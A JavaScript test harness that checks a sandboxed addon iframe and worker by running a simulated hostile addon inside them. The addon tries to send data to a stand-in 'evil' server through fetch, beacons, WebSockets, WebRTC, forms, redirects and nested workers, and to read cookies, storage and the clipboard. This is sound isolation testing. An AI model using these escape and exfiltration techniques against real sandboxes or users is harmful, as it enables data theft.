// What a hostile addon could try from its closed-off frame. Runs inside the built app's page and
// tells what each try came to. `evil` is a local server that must never hear anything.
async (evil, fontBase64, wavBase64) => {
  const TRY = `const out={};const T=async(n,f)=>{try{const r=await Promise.race([f(),new Promise(r=>setTimeout(()=>r('no answer'),1500))]);out[n]=String(r).slice(0,70)}catch(x){out[n]='blocked: '+(x&&x.name||x)}};const evil=${JSON.stringify(evil)};const ws=evil.replace('http','ws');`;
  const socket = (n) =>
    `await T('${n}',()=>new Promise((a,b)=>{const w=new WebSocket(ws+'/${n}');w.onopen=()=>a('open');w.onerror=()=>b('error')}));`;
  const store = (n) =>
    `await T('${n} storage',()=>new Promise((a,b)=>{const r=indexedDB.open('x');r.onsuccess=()=>a('opened');r.onerror=()=>b(r.error)}));`;
  const PEER =
    "(()=>{const R=window.RTCPeerConnection||window.webkitRTCPeerConnection;if(!R)return;const p=new R({iceServers:[{urls:'stun:127.0.0.1:8790'}]});p.createDataChannel('z');p.createOffer().then(o=>p.setLocalDescription(o))})()";
  const FRAME_BODY = `export default async function(inn){${TRY}
  await T('page title',()=>parent.document.title);await T('page call',()=>parent.location.href);await T('localStorage',()=>localStorage.length+' items');await T('cookies',()=>document.cookie+'|read');
  await T('private files',async()=>(await navigator.storage.getDirectory()).name||'opened');
  await T('bridge',()=>(window.lazyinnDesktop||window.Capacitor||window.androidBridge||window.require||window.process)?'there':'not there');
  await T('fetch',()=>fetch(evil+'/fetch',{mode:'no-cors'}).then(()=>'sent'));await T('beacon',()=>navigator.sendBeacon(evil+'/beacon','x')?'queued':'refused');${socket("panel")}${store("panel")}
  await T('image',()=>new Promise((a,b)=>{const i=new Image;i.onload=()=>a('loaded');i.onerror=()=>b('error');i.src=evil+'/image'}));
  await T('css',()=>{const s=document.createElement('style');s.textContent='@import url('+evil+'/css);body{background:url('+evil+'/cssbg)}';document.head.append(s);return 'tried'});
  await T('script',()=>new Promise((a,b)=>{const s=document.createElement('script');s.src=evil+'/script';s.onload=()=>a('loaded');s.onerror=()=>b('error');document.body.append(s)}));
  await T('links',()=>{for(const r of ['prefetch','preload','preconnect','modulepreload','dns-prefetch']){const l=document.createElement('link');l.rel=r;l.as='script';l.href=evil+'/link-'+r;document.head.append(l)}return 'tried'});
  await T('nested frame',()=>{const i=document.createElement('iframe');i.src=evil+'/nested';document.body.append(i);return 'tried'});
  await T('form',()=>{const f=document.createElement('form');f.action=evil+'/form';document.body.append(f);f.submit();return 'tried'});
  await T('popup',()=>window.open(evil+'/popup')?'opened':'refused');await T('move the app',()=>{top.location=evil+'/top';return 'tried'});
  await T('peer',()=>{new RTCPeerConnection();return 'started'});
  await T('peer in a blank frame',()=>{const i=document.createElement('iframe');document.body.append(i);const w=i.contentWindow;new w.RTCPeerConnection();return 'started'});
  const kid=async(h)=>{const i=document.createElement('iframe');i.srcdoc=h;document.body.append(i);await new Promise(r=>setTimeout(r,900));return 'tried'};
  await T('peer in a child frame',()=>kid(${JSON.stringify(`<script>${PEER}</script>`)}));
  await T('microphone',()=>navigator.mediaDevices.getUserMedia({audio:true}).then(()=>'got it'));await T('clipboard',()=>navigator.clipboard.readText());
  await T('wasm',async()=>{await WebAssembly.instantiate(new Uint8Array([0,97,115,109,1,0,0,0]));return 'ok'});
  inn.post(out);setTimeout(()=>{location=evil+'/leave?stolen=story'},100)}`;
  const WORKER = `onmessage=async(e)=>{${TRY}
  await T('fetch',()=>fetch(evil+'/wfetch',{mode:'no-cors'}).then(()=>'sent'));await T('importScripts',()=>{importScripts(evil+'/wimport');return 'loaded'});await T('import',()=>import(evil+'/wmodule').then(()=>'loaded'));
  ${socket("worker")}${store("worker")}await T('child worker',()=>{new Worker(evil+'/wchild');return 'tried'});await T('transport',()=>{const t=new WebTransport(evil.replace('http:','https:')+'/wt');return t.ready.then(()=>'open')});
  await T('private files',async()=>(await navigator.storage.getDirectory()).name||'opened');await T('caches',()=>caches.open('x').then(()=>'opened'));
  await T('nested blob worker',()=>new Promise((a)=>{const w=new Worker(URL.createObjectURL(new Blob(["fetch('"+evil+"/blobchild',{mode:'no-cors'}).then(()=>postMessage('sent'),()=>postMessage('blocked: fetch'))"])));w.onmessage=e=>a(e.data);w.onerror=()=>a('blocked: start')}));
  const child=(n,code,o)=>T(n,()=>new Promise((a)=>{const u=URL.createObjectURL(new Blob([code],{type:'text/javascript'}));const w=new Worker(u,o);URL.revokeObjectURL(u);w.onmessage=e=>a(e.data);w.onerror=()=>a('blocked: start')}));
  const peek="try{caches.keys().then(()=>postMessage('opened'),()=>postMessage('blocked: caches'))}catch{postMessage('blocked: caches')}";
  await child('caches in a child worker',peek);await child('caches in a module worker',peek,{type:'module'});
  await T('caches past the lock',()=>new Promise((a)=>{const u=URL.createObjectURL(new Blob([peek]));const W=new Worker(u).constructor;const w=new W(u);w.onmessage=e=>a(e.data);w.onerror=()=>a('blocked: start')}));
  await T('shared worker',()=>{new SharedWorker(URL.createObjectURL(new Blob([''])));return 'started'});
  e.ports[0].postMessage(JSON.stringify(out))}`;
  const MEDIA_FRAME = `export default async function(inn){
    const r={};
    try{const f=new FontFace("TestFont","url("+inn.asset("assets/font.woff2")+")");await f.load();r.font="ok"}catch(e){r.font="blocked: "+(e&&e.name||e)}
    r.sound=await new Promise(d=>{const a=new Audio();a.preload="auto";a.onloadedmetadata=()=>d("ok");a.onerror=()=>d("blocked");a.src=inn.asset("assets/beep.wav")});
    inn.post(r);
  }`;
  const RAF_FRAME = `export default function(inn){
    const times=[];
    const step=(t)=>{times.push(t);if(times.length>=10){inn.post({count:times.length,unique:new Set(times).size,times});return}requestAnimationFrame(step)};
    requestAnimationFrame(step);
  }`;

  const running = document.querySelector("iframe[sandbox]");
  if (!running) throw new Error("No addon is running, so there is no frame to copy");
  const baseSrcdoc = running.srcdoc;
  const wasmSrcdoc = baseSrcdoc.replace("blob:;", "blob: 'wasm-unsafe-eval';");

  const runInFrame = (boot, { allowWasm = false, style = "" } = {}) =>
    new Promise((resolve, reject) => {
      const frame = document.createElement("iframe");
      frame.setAttribute("sandbox", running.getAttribute("sandbox"));
      if (style) frame.style.cssText = style;
      frame.srcdoc = allowWasm ? wasmSrcdoc : baseSrcdoc;
      const { port1, port2 } = new MessageChannel();
      const cleanup = () => {
        removeEventListener("message", onWin);
        frame.remove();
        port1.close();
      };
      const timer = setTimeout(() => {
        cleanup();
        reject(new Error(`${boot.mode} never answered`));
      }, 40000);
      port1.onmessage = (event) => {
        clearTimeout(timer);
        const parsed = JSON.parse(event.data);
        const value = boot.mode === "frame" && parsed && parsed.t === "msg" ? parsed.d : parsed;
        resolve({ value, cleanup });
      };
      const onWin = (event) => {
        if (event.source !== frame.contentWindow || typeof event.data !== "object") return;
        if (event.data.ready) {
          frame.contentWindow.postMessage(boot, "*", [port2]);
        } else if (typeof event.data.failed === "string") {
          clearTimeout(timer);
          cleanup();
          reject(new Error(`frame failed: ${event.data.failed}`));
        }
      };
      addEventListener("message", onWin);
      document.body.append(frame);
    });

  const screen = {
    size: "desktop",
    width: window.innerWidth,
    height: window.innerHeight,
    touch: false,
  };
  const fromB64 = (b64, type) =>
    new Blob([Uint8Array.from(atob(b64), (c) => c.charCodeAt(0))], { type });

  const workerRes = await runInFrame({ mode: "worker", code: "", start: WORKER, init: null });
  workerRes.cleanup();

  const panelRes = await runInFrame({
    mode: "frame",
    code: FRAME_BODY,
    css: "",
    data: null,
    theme: {},
    screen,
    assets: {},
  });

  const wasmRes = await runInFrame(
    {
      mode: "frame",
      code: FRAME_BODY,
      css: "",
      data: null,
      theme: {},
      screen,
      assets: {},
    },
    { allowWasm: true },
  );

  // Wait briefly so any delayed location/redirect leak attempts would hit `evil`.
  await new Promise((resolve) => setTimeout(resolve, 1500));
  panelRes.cleanup();
  wasmRes.cleanup();

  const mediaRes = await runInFrame({
    mode: "frame",
    code: MEDIA_FRAME,
    css: "",
    data: null,
    theme: {},
    screen,
    assets: {
      "assets/font.woff2": fromB64(fontBase64, "font/woff2"),
      "assets/beep.wav": fromB64(wavBase64, "audio/wav"),
    },
  });
  mediaRes.cleanup();

  // Four visible frames running requestAnimationFrame simultaneously: each must get 1 call per refresh.
  const rafResults = await Promise.all(
    [0, 1, 2, 3].map((idx) =>
      runInFrame(
        { mode: "frame", code: RAF_FRAME, css: "", data: null, theme: {}, screen, assets: {} },
        { style: `position:fixed;top:0;left:${idx * 32}px;width:30px;height:30px;z-index:9999;` },
      ),
    ),
  );
  const raf = rafResults.map((r) => {
    r.cleanup();
    return r.value;
  });

  return {
    panel: panelRes.value,
    wasmPanel: wasmRes.value,
    worker: workerRes.value,
    media: mediaRes.value,
    raf: { frames: raf },
    page: location.origin,
  };
};
